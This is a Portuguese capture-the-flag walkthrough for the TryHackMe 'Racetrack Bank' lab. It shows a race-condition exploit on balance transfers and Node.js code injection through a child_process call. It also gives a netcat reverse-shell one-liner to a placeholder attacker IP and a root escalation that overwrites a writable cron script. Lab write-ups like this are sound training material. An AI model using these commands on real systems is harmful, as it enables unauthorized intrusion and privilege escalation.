# Racetrack Bank - guia de resolução

Sala: [Racetrack Bank](https://tryhackme.com/room/racetrackbank) · Challenge · Hard

Inicie a Lab Machine e use a Kali local na VPN. O objetivo é explorar a atualização concorrente de saldos para comprar o plano premium, alcançar o interpretador Node.js e aproveitar um script de limpeza executado por root.

## 1. Criar duas contas e observar a transferência

```bash
nmap -Pn -sC -sV -p22,80 <IP>
```

Abra o site da porta 80, registre duas contas de teste e entre na primeira. Ela recebe um saldo inicial de uma moeda. Envie essa moeda à segunda conta, interceptando a requisição de transferência no Burp Suite. Anote os campos de origem, destino e valor, além do cookie de sessão.

A transferência lê e grava o saldo sem impedir que duas requisições avancem ao mesmo tempo. No **Repeater**, crie um grupo com cerca de 30 cópias da mesma requisição e use **Send group in parallel**. Atualize o saldo da segunda conta. Se aumentou além do valor transferido, repita o processo nos dois sentidos, elevando o valor enviado conforme o saldo disponível, até alcançar 10.000 moedas. Mantenha o mesmo cookie da conta remetente em cada grupo e verifique o saldo entre lotes.

## 2. Comprar o plano premium e obter shell

Com 10.000 moedas, compre o plano premium. A função de calculadora que aparece avalia uma expressão no servidor Node.js. Teste primeiro uma expressão aritmética simples e depois uma chamada a `child_process` que devolva a saída de `id`. O corpo exato da requisição pode ser observado no Burp; substitua apenas o valor do campo de expressão:

```javascript
require('child_process').execSync('id').toString()
```

Se o resultado for exibido, inicie `nc -lvnp 4444` na Kali e faça a expressão executar uma conexão reversa:

```javascript
require('child_process').exec('rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <KALI_IP> 4444 > /tmp/f')
```

Confirme `id` na sessão recebida. O usuário é `brian`; leia `/home/brian/user.txt` para a primeira resposta.

## 3. Script de limpeza e flag de root

Examine `/home/brian/cleanup/cleanupscript.sh` e as permissões da pasta. O script pertence a root, mas a pasta pode ser alterada por `brian`. Observe o processo agendado com `pspy` ou consulte as tarefas cron acessíveis para confirmar que o script é executado como root. Faça uma cópia do original e substitua-o por um comando que copie a flag a um arquivo legível:

```bash
cd /home/brian/cleanup
ls -ld .; ls -l cleanupscript.sh
cp cleanupscript.sh /tmp/cleanupscript.original
rm cleanupscript.sh
printf '%s\n' '#!/bin/sh' 'cp /root/root.txt /home/brian/root_flag.txt' 'chmod 644 /home/brian/root_flag.txt' > cleanupscript.sh
chmod +x cleanupscript.sh
```

Espere o próximo disparo agendado, confirme a criação de `/home/brian/root_flag.txt` e leia a segunda resposta. Restaure o script original e encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | User flag | `THM{178...}` |
| - | 2 | Root flag | `THM{55a...}` |

## Arquivos auxiliares

Não há script auxiliar local. A requisição de transferência é capturada da sua própria sessão no Burp Suite e duplicada no Repeater; os demais comandos estão acima.
